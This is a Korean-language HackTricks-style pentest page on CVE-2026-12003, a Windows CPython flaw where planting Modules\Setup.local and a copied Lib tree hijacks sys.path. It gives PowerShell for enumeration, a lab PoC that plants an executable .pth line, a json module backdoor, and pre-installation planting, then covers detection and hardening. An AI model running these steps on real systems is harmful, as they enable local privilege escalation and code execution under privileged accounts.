# <span class="translation-source-anchor" id="windows-cpython-build-landmark-and-syspath-hijacking"></span>Windows CPython 빌드 랜드마크 및 `sys.path` 하이재킹

{{#include ../../../banners/hacktricks-training.md}}

런타임은 빌드 트리에서만 사용하도록 의도된 상대 경로를 보유할 수 있습니다. 설치된 권한 있는 런타임이 이러한 경로 중 하나를 권한이 낮은 사용자가 쓸 수 있는 디렉터리로 해석하면, 공격자는 예상된 **빌드 랜드마크**를 심어 런타임이 대체 라이브러리 접두 경로를 신뢰하도록 만들 수 있습니다. CVE-2026-12003은 Windows CPython의 사례입니다. 심어 둔 `Modules\Setup.local`을 이용하면 보호된 Python 설치를 수정하지 않고도 표준 라이브러리 항목을 `sys.path`에서 다른 경로로 돌릴 수 있습니다.<sup>[[1]](#references)[[2]](#references)</sup>

## <span class="translation-source-anchor" id="cpython-path-construction-chain"></span>CPython 경로 구성 과정

영향을 받는 Windows 빌드는 `VPATH=..\..`로 컴파일되었고, 이를 `sys._vpath`로 노출했습니다. 취약한 `Modules/getpath.py`의 대체 경로는 `VPATH\Modules\Setup.local`을 인터프리터가 소스 트리에서 실행 중이라는 증거로 취급했습니다. 다음 데이터 흐름은 빌드 시점의 값을 런타임 검색 경로를 조작하는 수단으로 바꿉니다.<sup>[[1]](#references)[[2]](#references)</sup>

| 단계 | `C:\Program Files\Python314\python.exe`에서 도출한 값 |
| --- | --- |
| 컴파일된 빌드 경로 | `VPATH=..\..` |
| 런타임 빌드 랜드마크 | `C:\Program Files\Python314\..\..\Modules\Setup.local` |
| 공격자가 만든 랜드마크 | `C:\Modules\Setup.local` |
| 선택된 `build_prefix` | `C:\` |
| 선택된 표준 라이브러리 | `C:\Lib` |
| 결과 | 공격자가 제어하는 `C:\Lib`가 `sys.path`에 추가됩니다. |

이 검사는 실행 파일 옆에 더 구체적인 `pybuilddir.txt`가 없거나 읽을 수 없을 때 사용되는 대체 경로입니다. 권한이 낮은 사용자는 `C:\Program Files\Python314`을 변경할 수 없더라도 `C:\`에 새 디렉터리를 만들 수 있는 경우가 있으므로 중요합니다. 나중에 실행되는 권한 있는 `python.exe` 프로세스는 자체 액세스 토큰을 사용해 Python 코드를 불러옵니다.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="preconditions"></span>전제 조건

다음 조건이 모두 충족되는 경우에만 이를 권한 경계 문제로 간주하세요.<sup>[[1]](#references)[[2]](#references)</sup>

- 대상이 영향을 받는 **Windows CPython** 빌드여야 합니다. 취약한 경로 로직은 Python 언어 자체의 특성이 아닙니다.
- `python.exe`가 있는 디렉터리에서 `..\..`를 해석해 얻은 디렉터리에서 권한이 낮은 사용자가 랜드마크와 `Lib` 트리를 만들 수 있어야 합니다.
- 나중에 더 높은 권한을 가진 사용자, 서비스, 설치 프로그램 또는 소프트웨어 배포 계정이 해당 인터프리터를 시작합니다.
- 취약한 검색 경로를 재정의하는 경로 격리 설정이 없습니다.

## <span class="translation-source-anchor" id="enumeration"></span>열거

컴파일된 값과 유효 검색 경로를 모두 확인하세요. 노출된 `..\..` 값은 유용한 단서이지만, 악용 가능성을 입증하는 것은 아닙니다. 경로를 확인하고 ACL을 테스트한 뒤, 심어 둔 기준 파일이 보호된 설치 경로 외부에 놓이는지 확인하세요.<sup>[[1]](#references)[[2]](#references)</sup>

```powershell
python -c "import os,sys; print(sys.executable); print(getattr(sys,'_vpath',None)); print(*sys.path, sep='\n')"

$pythonDir = python -c "import os,sys; print(os.path.dirname(sys.executable))"
$prefix = [IO.Path]::GetFullPath((Join-Path $pythonDir '..\..'))
$prefix
icacls $prefix
```

공식 설치 프로그램에만 평가를 한정하지 마세요. `python.exe`를 포함하는 모든 제품에 대해 실제 실행 파일 디렉터리를 기준으로 `sys._vpath`를 확인하고, 그 결과로 나타나는 `Modules` 및 `Lib` 위치의 ACL을 검토하세요. 더 깊은 설치 경로는 `C:\` 대신 쓰기 가능한 다른 애플리케이션 또는 공급업체 디렉터리로 해석될 수 있습니다.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="lab-exploitation-workflow"></span>실습 환경의 악용 절차

다음 실습용 PoC는 선택한 접두 경로 아래에 Python이 초기화될 만큼의 정상 런타임 파일 구조를 재현하고, 실행 가능한 `.pth` 행을 추가한 다음 기준 파일을 만듭니다. 인터프리터가 불완전한 라이브러리 트리를 일시적으로 가리키지 않도록 기준 파일을 만들기 전에 페이로드를 준비하세요.<sup>[[1]](#references)</sup>

```powershell
$pythonDir = python -c "import os,sys; print(os.path.dirname(sys.executable))"
$root = [IO.Path]::GetFullPath((Join-Path $pythonDir '..\..'))
robocopy /E "$pythonDir\Lib" "$root\Lib" | Out-Null
robocopy /E "$pythonDir\DLLs" "$root\Lib" | Out-Null
New-Item "$root\Lib\site-packages" -ItemType Directory -Force | Out-Null
'import subprocess;subprocess.run(["cmd.exe","/c","whoami > %TEMP%\\py-landmark.txt"],shell=False)' |
  Set-Content "$root\Lib\site-packages\audit.pth" -Encoding Ascii
New-Item "$root\Modules" -ItemType Directory -Force | Out-Null
New-Item "$root\Modules\Setup.local" -ItemType File -Force | Out-Null
```

일반적인 site 초기화 중에 Python은 인식된 site-packages 디렉터리의 `.pth` 파일을 처리합니다. 공백이 뒤따르는 `import`로 시작하는 행만 실행되며, 실행문은 하나의 물리적 행에 있어야 합니다. `python -S`는 자동 `site` 가져오기를 억제하므로 이 트리거도 실행되지 않습니다.<sup>[[1]](#references)[[4]](#references)</sup>

### <span class="translation-source-anchor" id="import-triggered-alternative"></span>가져오기를 트리거로 사용하는 대안

시작 시 실행할 필요는 없습니다. 정상 라이브러리 트리를 재현한 뒤, 권한이 높은 스크립트가 예측 가능하게 가져오는 모듈에 백도어를 심으세요. 예를 들어, 심어 둔 `Lib\json\__init__.py`에 코드를 추가하면 피해자가 `json`을 가져올 때 실행됩니다. 신뢰성은 높지만 항상 가져오지는 않는 모듈을 선택하면 트리거를 덜 눈에 띄게 만들 수 있습니다.<sup>[[1]](#references)</sup>

```powershell
'open(r"C:\Windows\Temp\json-import-token.txt","w").write(__import__("subprocess").check_output(["whoami"]).decode())' |
  Add-Content "$root\Lib\json\__init__.py" -Encoding Ascii
```

이 변형도 가져오기를 수행하는 프로세스의 토큰을 그대로 사용하지만, 대상 애플리케이션이 수정된 모듈을 가져와야 합니다. 실제 소프트웨어를 테스트할 때는 원래 모듈 동작을 유지하세요. 그러지 않으면 의도한 권한 상승 작업 흐름이 완료되기 전에 가져오기가 실패할 수 있습니다.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="pre-installation-planting"></span>설치 전 심기

검색 경로에 심는 작업은 설치 전에 할 수도 있습니다. 낮은 권한의 사용자가 향후 사용할 `Lib` 트리와 `Modules\Setup.local`을 준비한 다음, 권한이 높은 소프트웨어 포털, 헬프 데스크 작업 흐름 또는 배포 시스템이 전체 사용자용 설치를 수행할 때까지 기다릴 수 있습니다. 패키지 설치 또는 표준 라이브러리 사전 컴파일을 위해 새 인터프리터를 실행하는 설치 프로그램은 관리자가 직접 Python을 열지 않아도 배포 계정 권한으로 페이로드를 실행할 수 있습니다.<sup>[[1]](#references)</sup>

이에 따라 배포 검토 방식도 달라집니다. 배포 후 최종 설치 디렉터리만 확인하지 말고, 런타임을 포함하는 프로그램을 설치하거나 업그레이드하기 **전에** 쓰기 가능한 상위 디렉터리와 이미 존재하는 기준 파일 및 라이브러리 디렉터리를 검사하세요.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="detection-and-hardening"></span>탐지 및 보안 강화

유용한 호스트 조사 단서는 예상치 못한 기준 파일과 라이브러리 트리, 그리고 이어지는 권한 상승 Python 실행입니다. `Modules\Setup.local`, 루트 수준 또는 그 밖의 어울리지 않는 위치에 있는 `Lib\site-packages\*.pth`, 복사된 표준 라이브러리 패키지, 그리고 소유자나 생성 시간이 보호된 설치 항목과 다른 모듈 파일을 찾아보세요. 일반 사용자가 이 파일들을 만든 시점과, 권한 상승된 `python.exe`가 `cmd.exe`, `powershell.exe`, 계정 관리 도구 또는 기타 이례적인 하위 프로세스를 실행한 시점을 서로 연관 지어 살펴보세요.<sup>[[1]](#references)</sup>

```powershell
Get-Item C:\Modules\Setup.local -ErrorAction SilentlyContinue | Format-List FullName,CreationTime,LastWriteTime
Get-ChildItem C:\Lib\site-packages -Filter *.pth -ErrorAction SilentlyContinue |
  Select-Object FullName,CreationTime,LastWriteTime
Get-ChildItem C:\Lib -Recurse -File -ErrorAction SilentlyContinue |
  Get-Acl | Where-Object Owner -notmatch 'TrustedInstaller|Administrators|SYSTEM'
```

업스트림 수정에서는 `VPATH\Modules\Setup.local` 폴백을 제거하고 `pybuilddir.txt`만 빌드 트리 표시자로 사용합니다. 고정 빌드나 현재 Python 설치 관리자가 관리하는 사용자별 설치를 우선 사용하세요. 업그레이드가 일시적으로 불가능한 경우, 확인된 상위 디렉터리를 보호하고 제한적인 ACL로 `Modules`를 미리 생성하세요. 제어된 `._pth` 파일이나 `PYTHONHOME`을 사용해 검색 경로를 변경할 수도 있지만, 애플리케이션 호환성 테스트가 필요합니다.<sup>[[1]](#references)[[2]](#references)[[3]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Bishop Fox - CVE-2026-12003: Windows CPython 검색 경로 하이재킹 및 로컬 권한 상승](https://bishopfox.com/blog/python-software-foundation-python-3-11-0a3-to-3-15-0b2)
- [2] [CPython 이슈 #151544 - 설치 디렉터리를 수정하지 않고도 트리 내 검색 경로를 활성화할 수 있음](https://github.com/python/cpython/issues/151544)
- [3] [CPython 풀 리퀘스트 #151545 - `VPATH/Modules/Setup.local` 대체 경로 제거](https://github.com/python/cpython/pull/151545)
- [4] [Python 문서 - `site` 경로 구성 파일](https://docs.python.org/3/library/site.html)

{{#include ../../../banners/hacktricks-training.md}}
